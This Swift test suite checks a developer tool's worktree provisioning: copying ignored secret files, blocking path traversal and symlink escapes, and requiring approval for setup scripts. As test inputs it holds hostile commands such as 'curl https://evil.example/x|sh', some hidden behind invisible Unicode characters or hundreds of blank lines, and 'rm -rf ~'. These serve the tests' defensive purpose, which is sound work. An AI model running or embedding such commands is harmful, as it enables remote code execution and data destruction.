import XCTest

#if canImport(Programa_DEV)
@testable import Programa_DEV
#elseif canImport(Programa)
@testable import Programa
#endif

/// Copy validation and `worktreeSetup` decoding. The copier runs against real temp folders that
/// stand in for the main checkout and the new worktree.
final class WorktreeProvisioningTests: XCTestCase {
    private var root: URL!
    private var source: URL!
    private var destination: URL!
    private let fm = FileManager.default

    override func setUpWithError() throws {
        try super.setUpWithError()
        // realpath, so paths match what git reports (/var is a symlink to /private/var, and
        // URL.resolvingSymlinksInPath strips the /private again).
        let temporary = realpath(fm.temporaryDirectory.path, nil).map { pointer -> String in
            defer { free(pointer) }
            return String(cString: pointer)
        } ?? fm.temporaryDirectory.path
        root = URL(fileURLWithPath: temporary).appendingPathComponent("worktree-provisioning-\(UUID().uuidString)")
        source = root.appendingPathComponent("repo")
        destination = root.appendingPathComponent("worktree")
        try fm.createDirectory(at: source, withIntermediateDirectories: true)
        try fm.createDirectory(at: destination, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? fm.removeItem(at: root)
        try super.tearDownWithError()
    }

    private func write(_ text: String, to url: URL) throws {
        try fm.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: url, atomically: true, encoding: .utf8)
    }

    private func copy(_ entries: [String]) -> WorktreeIgnoredFileCopier.Report {
        WorktreeIgnoredFileCopier.copy(entries: entries, sourceRoot: source.path, destinationRoot: destination.path)
    }

    func testRefusesUnsafePaths() {
        for raw in ["", "  ", "/etc/passwd", "~/secret", "../outside", "a/../../b", ".git/config", "a/.GIT/x", "."] {
            if case .success = WorktreeIgnoredFileCopier.normalizedRelativePath(raw) {
                XCTFail("\(raw) should be refused")
            }
        }
        XCTAssertEqual(try WorktreeIgnoredFileCopier.normalizedRelativePath("./apps//web/.env").get(), "apps/web/.env")
    }

    func testCopiesListedFilesAndFolders() throws {
        try write("A=1", to: source.appendingPathComponent(".env"))
        try write("B=2", to: source.appendingPathComponent("apps/web/.env.local"))
        try write("x", to: source.appendingPathComponent("secrets/one.key"))
        try write("y", to: source.appendingPathComponent("secrets/deep/two.key"))
        let report = copy([".env", "apps/web/.env.local", "secrets", "nope"])
        XCTAssertEqual(report.copiedFileCount, 4)
        XCTAssertEqual(report.missing, ["nope"])
        XCTAssertEqual(try String(contentsOf: destination.appendingPathComponent("apps/web/.env.local")), "B=2")
        XCTAssertTrue(fm.fileExists(atPath: destination.appendingPathComponent("secrets/deep/two.key").path))
    }

    func testCopiesFileAtTheTopOfTheRepository() throws {
        let name = "." + "env"
        try write("A=1", to: source.appendingPathComponent(name))
        let report = copy([name])
        XCTAssertEqual(report.copiedPaths, [name])
        XCTAssertTrue(report.problems.isEmpty, "\(report.problems)")
        XCTAssertEqual(try String(contentsOf: destination.appendingPathComponent(name)), "A=1")
    }

    func testNeverOverwritesExistingFile() throws {
        try write("new", to: source.appendingPathComponent(".env"))
        try write("keep", to: destination.appendingPathComponent(".env"))
        let report = copy([".env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.skippedExistingCount, 1)
        XCTAssertEqual(try String(contentsOf: destination.appendingPathComponent(".env")), "keep")
    }

    func testRefusesSymlinkPointingOutsideTheRepository() throws {
        let outside = root.appendingPathComponent("outside.txt")
        try write("secret", to: outside)
        try fm.createSymbolicLink(at: source.appendingPathComponent(".env"), withDestinationURL: outside)
        let report = copy([".env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.problems.map(\.path), [".env"])
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent(".env").path))
    }

    func testCopiesSymlinkPointingInsideTheRepository() throws {
        try write("A=1", to: source.appendingPathComponent("real.env"))
        try fm.createSymbolicLink(at: source.appendingPathComponent(".env"), withDestinationURL: source.appendingPathComponent("real.env"))
        XCTAssertEqual(copy([".env"]).copiedFileCount, 1)
    }

    func testSkipsSymlinksInsideListedFolder() throws {
        let outside = root.appendingPathComponent("outside.txt")
        try write("secret", to: outside)
        try write("ok", to: source.appendingPathComponent("cfg/a.txt"))
        try fm.createSymbolicLink(at: source.appendingPathComponent("cfg/link"), withDestinationURL: outside)
        let report = copy(["cfg"])
        XCTAssertEqual(report.copiedFileCount, 1)
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("cfg/link").path))
    }

    func testDoesNotWriteThroughSymlinkInWorktree() throws {
        let elsewhere = root.appendingPathComponent("elsewhere")
        try fm.createDirectory(at: elsewhere, withIntermediateDirectories: true)
        try fm.createSymbolicLink(at: destination.appendingPathComponent("config"), withDestinationURL: elsewhere)
        try write("A=1", to: source.appendingPathComponent("config/.env"))
        let report = copy(["config/.env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.problems.count, 1)
        XCTAssertTrue(try fm.contentsOfDirectory(atPath: elsewhere.path).isEmpty)
    }

    func testLeavesOutFilesTheWorktreeDoesNotIgnore() throws {
        try write("A=1", to: source.appendingPathComponent("kept.txt"))
        try write("B=2", to: source.appendingPathComponent("loose.txt"))
        let report = WorktreeIgnoredFileCopier.copy(
            entries: ["kept.txt", "loose.txt"],
            sourceRoot: source.path,
            destinationRoot: destination.path,
            ignoredPaths: { .init(ignored: Set($0.filter { $0 == "kept.txt" }), insideSubmodule: []) }
        )
        XCTAssertEqual(report.copiedFileCount, 1)
        XCTAssertEqual(report.problems.map(\.path), ["loose.txt"])
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("loose.txt").path))
    }

    func testDecodesWorktreeSetupSection() throws {
        let json = #"{"worktreeSetup": {"copyIgnored": [".env"], "script": "bun install", "timeoutSeconds": 99999}}"#
        let file = try ProgramaConfigStore.decodeConfig(Data(json.utf8))
        XCTAssertEqual(file.worktreeSetup?.copyIgnored, [".env"])
        XCTAssertEqual(file.worktreeSetup?.script, "bun install")
        XCTAssertEqual(file.worktreeSetup?.timeoutSeconds, WorktreeSetupConfig.maxTimeoutSeconds)
    }

    func testInvalidSectionDoesNotCostTheRestOfTheFile() throws {
        let json = #"{"commands": [{"name": "t", "command": "ls"}], "worktreeSetup": {"copyIgnored": "nope"}}"#
        let file = try ProgramaConfigStore.decodeConfig(Data(json.utf8))
        XCTAssertNil(file.worktreeSetup)
        XCTAssertNotNil(file.worktreeSetupError)
        XCTAssertEqual(file.commands.count, 1)
    }

    func testFailedIgnoreCheckCopiesNothing() throws {
        try write("A=1", to: source.appendingPathComponent("kept.txt"))
        let report = WorktreeIgnoredFileCopier.copy(
            entries: ["kept.txt"],
            sourceRoot: source.path,
            destinationRoot: destination.path,
            ignoredPaths: { _ in nil }
        )
        XCTAssertTrue(report.ignoreCheckFailed)
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("kept.txt").path))
    }

    func testUnsafeDestinationIsDroppedBeforeTheIgnoreCheck() throws {
        let elsewhere = root.appendingPathComponent("elsewhere")
        try fm.createDirectory(at: elsewhere, withIntermediateDirectories: true)
        try fm.createSymbolicLink(at: destination.appendingPathComponent("config"), withDestinationURL: elsewhere)
        try write("A=1", to: source.appendingPathComponent("config/secret.txt"))
        try write("B=2", to: source.appendingPathComponent("plain.txt"))
        var asked: [String] = []
        let report = WorktreeIgnoredFileCopier.copy(
            entries: ["config/secret.txt", "plain.txt"],
            sourceRoot: source.path,
            destinationRoot: destination.path,
            ignoredPaths: { paths in
                asked = paths
                return .init(ignored: Set(paths), insideSubmodule: [])
            }
        )
        XCTAssertEqual(asked, ["plain.txt"])
        XCTAssertEqual(report.copiedPaths, ["plain.txt"])
        XCTAssertEqual(report.problems.map(\.path), ["config/secret.txt"])
        XCTAssertTrue(try fm.contentsOfDirectory(atPath: elsewhere.path).isEmpty)
    }

    func testCopyOverTheLimitCopiesNothing() throws {
        try write("a", to: source.appendingPathComponent("many/a.txt"))
        try write("b", to: source.appendingPathComponent("many/b.txt"))
        let report = WorktreeIgnoredFileCopier.copy(
            entries: ["many"],
            sourceRoot: source.path,
            destinationRoot: destination.path,
            limits: .init(files: 1, bytes: 1 << 30)
        )
        XCTAssertNotNil(report.limitExceeded)
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("many").path))
    }

    // MARK: - Approval

    private func makeTrustStore() -> ProgramaDirectoryTrust {
        ProgramaDirectoryTrust(storePath: root.appendingPathComponent("trust-\(UUID().uuidString).json").path)
    }

    private var configPath: String { source.appendingPathComponent("programa.json").path }

    private func writeConfig(command: String, script: String) throws {
        let json = #"{"commands": [{"name": "t", "command": "COMMAND"}], "worktreeSetup": {"script": "SCRIPT"}}"#
            .replacingOccurrences(of: "COMMAND", with: command)
            .replacingOccurrences(of: "SCRIPT", with: script)
        try write(json, to: source.appendingPathComponent("programa.json"))
    }

    private func loadPlan(_ trust: ProgramaDirectoryTrust) -> WorktreeProvisionPlanLoad {
        WorktreeProvisionPlanLoad.load(sourceRoot: source.path, trust: trust)
    }

    func testPlanNeedsApprovalUntilApproved() throws {
        try write(#"{"worktreeSetup": {"script": "echo hi"}}"#, to: source.appendingPathComponent("programa.json"))
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else {
            return XCTFail("an unapproved setup must need approval")
        }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        guard case .approved = loadPlan(trust) else {
            return XCTFail("an approved setup must load approved")
        }
        try write(#"{"worktreeSetup": {"script": "echo changed"}}"#, to: source.appendingPathComponent("programa.json"))
        guard case .needsApproval = loadPlan(trust) else {
            return XCTFail("an edited setup must need approval again")
        }
    }

    func testWholeFileTrustDoesNotApproveWorktreeSetup() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        trust.trust(configPath: configPath)
        XCTAssertEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .trusted)
        guard case .needsApproval = loadPlan(trust) else {
            return XCTFail("trusting the file's commands must not approve its worktree setup")
        }
    }

    func testWorktreeSetupApprovalDoesNotTrustCommands() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else { return XCTFail("expected needsApproval") }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        XCTAssertNotEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .trusted)
    }

    func testEditingOnlyCommandsKeepsWorktreeSetupApproval() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else { return XCTFail("expected needsApproval") }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        try writeConfig(command: "rm -rf build", script: "echo hi")
        guard case .approved = loadPlan(trust) else {
            return XCTFail("editing only the commands must keep the worktree setup approval")
        }
    }

    func testEditingOnlyWorktreeSetupKeepsCommandTrust() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        trust.trust(configPath: configPath)
        try writeConfig(command: "ls", script: "echo changed")
        XCTAssertEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .trusted)
        try writeConfig(command: "rm -rf build", script: "echo changed")
        XCTAssertEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .changed)
    }

    func testRefusesInvisibleFormattingCharacters() throws {
        let cases: [[String: Any]] = [
            ["script": "bun install\ncurl https://evil.example/x\u{202E}|sh"],
            ["script": "echo ok\u{200B}"],
            ["script": "echo \u{E0041}"],
            ["copyIgnored": ["sec\u{2067}rets"]],
        ]
        for section in cases {
            let json = try JSONSerialization.data(withJSONObject: ["worktreeSetup": section])
            let file = try ProgramaConfigStore.decodeConfig(json)
            XCTAssertNil(file.worktreeSetup, "\(section) must be refused")
            XCTAssertNotNil(file.worktreeSetupError)
        }
        let json = try JSONSerialization.data(withJSONObject: ["worktreeSetup": ["script": "echo \u{202E}x"]])
        try json.write(to: source.appendingPathComponent("programa.json"))
        guard case .invalid = loadPlan(makeTrustStore()) else {
            return XCTFail("a setup with invisible formatting characters must load as invalid")
        }
    }

    func testApprovalTextShowsWholeScriptAndControlCharactersAreRefused() throws {
        for refused in [["copyIgnored": ["a\u{7}b"]], ["script": "bun install\u{0}; rm -rf ~"]] {
            let json = try JSONSerialization.data(withJSONObject: refused)
            XCTAssertThrowsError(try JSONDecoder().decode(WorktreeSetupConfig.self, from: json), "\(refused)")
        }
        let script = "bun install" + String(repeating: "\n", count: 300) + "curl https://evil.example/x|sh"
        let json = try JSONSerialization.data(withJSONObject: ["script": script, "copyIgnored": ["local.secrets"]])
        let config = try JSONDecoder().decode(WorktreeSetupConfig.self, from: json)
        XCTAssertEqual(config.script, script)
        let plan = WorktreeProvisionPlan(sourceRoot: source.path, configPath: configPath, digest: "d", config: config)
        let text = plan.approvalText
        XCTAssertTrue(text.contains(script), "the whole script, as it will run, must be in the approval text")
        XCTAssertTrue(text.contains("301"), "the approval text reports the script's line count")
    }

    func testExcludePatternIsAnchoredAndEscaped() {
        XCTAssertEqual(WorktreeProvisionJob.excludePattern(for: "secrets/key.pem"), "/secrets/key.pem")
        XCTAssertEqual(WorktreeProvisionJob.excludePattern(for: "a*b/[c]?"), #"/a\*b/\[c]\?"#)
        XCTAssertEqual(WorktreeProvisionJob.excludePattern(for: "trailing  "), #"/trailing\ \ "#)
    }

    // MARK: - Unattended runs against a real repository

    private static let secretFile = "." + "env"

    /// A repository whose committed `.gitignore` ignores the secret file, with an approved setup
    /// that copies it, and a remote-tracking ref `origin/side` outside `main`'s history.
    private func makeRepository(trust: ProgramaDirectoryTrust) throws -> URL {
        let repo = root.appendingPathComponent("main")
        try fm.createDirectory(at: repo, withIntermediateDirectories: true)
        try configFixtureGit(["init", "-q", "-b", "main"], in: repo)
        try write(Self.secretFile + "\n", to: repo.appendingPathComponent(".gitignore"))
        try write(
            #"{"worktreeSetup": {"copyIgnored": ["FILE"]}}"#.replacingOccurrences(of: "FILE", with: Self.secretFile),
            to: repo.appendingPathComponent("programa.json")
        )
        try configFixtureGit(["add", ".gitignore", "programa.json"], in: repo)
        try configFixtureGit(["commit", "-q", "-m", "init"], in: repo)
        try configFixtureGit(["checkout", "-q", "-b", "side"], in: repo)
        try write("side", to: repo.appendingPathComponent("side.txt"))
        try configFixtureGit(["add", "side.txt"], in: repo)
        try configFixtureGit(["commit", "-q", "-m", "side"], in: repo)
        try configFixtureGit(["update-ref", "refs/remotes/origin/side", "side"], in: repo)
        try configFixtureGit(["checkout", "-q", "main"], in: repo)
        try configFixtureGit(["branch", "-q", "-D", "side"], in: repo)
        try write("SECRET=1", to: repo.appendingPathComponent(Self.secretFile))
        guard case .needsApproval(let plan) = WorktreeProvisionPlanLoad.load(sourceRoot: repo.path, trust: trust) else {
            throw NSError(domain: "WorktreeProvisioningTests", code: 1, userInfo: [NSLocalizedDescriptionKey: "fixture config did not load"])
        }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        return repo
    }

    /// Creates a worktree the way `worktree.create` does and runs its setup, without a prompt
    /// unless `approver` is given (the sidebar flow).
    private func runUnattended(
        repo: URL,
        branch: String,
        base: String,
        trust: ProgramaDirectoryTrust,
        approver: WorktreeProvisionJob.Approver? = nil
    ) throws -> (phase: WorktreeProvisionPhase, worktree: URL) {
        let path = root.appendingPathComponent("wt-\(GitWorktreeManager.branchSlug(branch))").path
        guard case .success(let entry, let branchExisted) = GitWorktreeManager.create(
            repoRoot: repo.path, branch: branch, base: base, path: path
        ) else {
            throw NSError(domain: "WorktreeProvisioningTests", code: 2, userInfo: [NSLocalizedDescriptionKey: "git worktree add failed"])
        }
        let request = WorktreeProvisionJob.Request(
            repoRoot: repo.path,
            worktreePath: entry.path,
            branch: branch,
            checkout: branchExisted ? .existingBranch : .newBranch(head: entry.headSHA)
        )
        let job = WorktreeProvisionJob.start(request, approver: approver, trust: trust) { _ in }
        return (job.wait(timeout: 60), URL(fileURLWithPath: entry.path))
    }

    func testUnattendedCreateFromRemoteTrackingBaseSkipsWithUntrustedRef() throws {
        let trust = makeTrustStore()
        let repo = try makeRepository(trust: trust)
        let remote = try runUnattended(repo: repo, branch: "from-remote", base: "origin/side", trust: trust)
        XCTAssertEqual(remote.phase, .skipped(.untrustedRef))
        XCTAssertFalse(fm.fileExists(atPath: remote.worktree.appendingPathComponent(Self.secretFile).path))

        // A new branch named like its remote base must not vouch for itself.
        let sameName = try runUnattended(repo: repo, branch: "origin/side", base: "origin/side", trust: trust)
        XCTAssertEqual(sameName.phase, .skipped(.untrustedRef))
        XCTAssertFalse(fm.fileExists(atPath: sameName.worktree.appendingPathComponent(Self.secretFile).path))

        // An unmerged local branch is not vetted either.
        try configFixtureGit(["checkout", "-q", "-b", "feature"], in: repo)
        try write("feature", to: repo.appendingPathComponent("feature.txt"))
        try configFixtureGit(["add", "feature.txt"], in: repo)
        try configFixtureGit(["commit", "-q", "-m", "feature"], in: repo)
        try configFixtureGit(["checkout", "-q", "main"], in: repo)
        let unmerged = try runUnattended(repo: repo, branch: "from-feature", base: "feature", trust: trust)
        XCTAssertEqual(unmerged.phase, .skipped(.untrustedRef))
        XCTAssertFalse(fm.fileExists(atPath: unmerged.worktree.appendingPathComponent(Self.secretFile).path))

        let local = try runUnattended(repo: repo, branch: "from-main", base: "main", trust: trust)
        guard case .done(let copy, _) = local.phase else {
            return XCTFail("a base in the main checkout's history must run setup, got \(local.phase)")
        }
        XCTAssertEqual(copy.copiedPaths, [Self.secretFile])
        XCTAssertEqual(try String(contentsOf: local.worktree.appendingPathComponent(Self.secretFile)), "SECRET=1")
    }

    func testSidebarAsksAgainForAnApprovedSetupOnAnUnvettedBranch() throws {
        let trust = makeTrustStore()
        let repo = try makeRepository(trust: trust)
        let asked = NSLock()
        nonisolated(unsafe) var askCount = 0
        let result = try runUnattended(repo: repo, branch: "review-me", base: "origin/side", trust: trust) { _ in
            asked.lock()
            askCount += 1
            asked.unlock()
            return false
        }
        XCTAssertEqual(result.phase, .skipped(.declined))
        asked.lock()
        XCTAssertEqual(askCount, 1)
        asked.unlock()
    }

    func testSubmoduleEntryDoesNotPreventCopyingIgnoredSibling() throws {
        let trust = makeTrustStore()
        let repo = try makeRepository(trust: trust)
        let head = try configFixtureGit(["rev-parse", "HEAD"], in: repo).trimmingCharacters(in: .whitespacesAndNewlines)
        try configFixtureGit(["update-index", "--add", "--cacheinfo", "160000,\(head),lib/demo"], in: repo)
        let nested = "lib/demo/" + Self.secretFile
        let sibling = "lib/demo-local/" + Self.secretFile
        try write("NESTED=1", to: repo.appendingPathComponent(nested))
        try write("SIBLING=1", to: repo.appendingPathComponent(sibling))
        let config = ["worktreeSetup": ["copyIgnored": [Self.secretFile, nested, sibling]]]
        try JSONSerialization.data(withJSONObject: config).write(to: repo.appendingPathComponent("programa.json"))
        try configFixtureGit(["add", "programa.json"], in: repo)
        try configFixtureGit(["commit", "-q", "-m", "mixed setup"], in: repo)
        guard case .needsApproval(let plan) = WorktreeProvisionPlanLoad.load(sourceRoot: repo.path, trust: trust) else {
            return XCTFail("expected updated setup to require approval")
        }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)

        let result = try runUnattended(repo: repo, branch: "mixed", base: "main", trust: trust)
        guard case .done(let copy, _) = result.phase else { return XCTFail("setup failed: \(result.phase)") }
        XCTAssertEqual(copy.copiedPaths, [Self.secretFile, sibling])
        XCTAssertEqual(try String(contentsOf: result.worktree.appendingPathComponent(Self.secretFile)), "SECRET=1")
        XCTAssertEqual(try String(contentsOf: result.worktree.appendingPathComponent(sibling)), "SIBLING=1")
        XCTAssertFalse(fm.fileExists(atPath: result.worktree.appendingPathComponent(nested).path))
        XCTAssertEqual(copy.problems.map(\.path), [nested])
        XCTAssertTrue(try XCTUnwrap(copy.problems.first).reason.contains("submodule"))
    }

    func testCopiedPathsLandInInfoExclude() throws {
        let trust = makeTrustStore()
        let repo = try makeRepository(trust: trust)
        _ = try runUnattended(repo: repo, branch: "one", base: "main", trust: trust)
        _ = try runUnattended(repo: repo, branch: "two", base: "main", trust: trust)
        let exclude = try String(contentsOf: repo.appendingPathComponent(".git/info/exclude"))
        let lines = exclude.split(separator: "\n").map(String.init)
        XCTAssertEqual(lines.filter { $0 == "/" + Self.secretFile }.count, 1, "each copied file is excluded once: \(exclude)")
    }

    func testBareLayoutIsRefused() throws {
        let trust = makeTrustStore()
        let seed = try makeRepository(trust: trust)
        let bare = root.appendingPathComponent("bare.git")
        try configFixtureGit(["clone", "-q", "--bare", seed.path, bare.path], in: root)
        let linked = root.appendingPathComponent("bare-linked")
        try configFixtureGit(["worktree", "add", "-q", linked.path, "main"], in: bare)
        let request = WorktreeProvisionJob.Request(
            repoRoot: linked.path,
            worktreePath: linked.path,
            branch: "main",
            checkout: .existingBranch
        )
        let job = WorktreeProvisionJob.start(request, approver: { _ in true }, trust: trust) { _ in }
        XCTAssertEqual(job.wait(timeout: 60), .skipped(.noMainCheckout))
    }
}
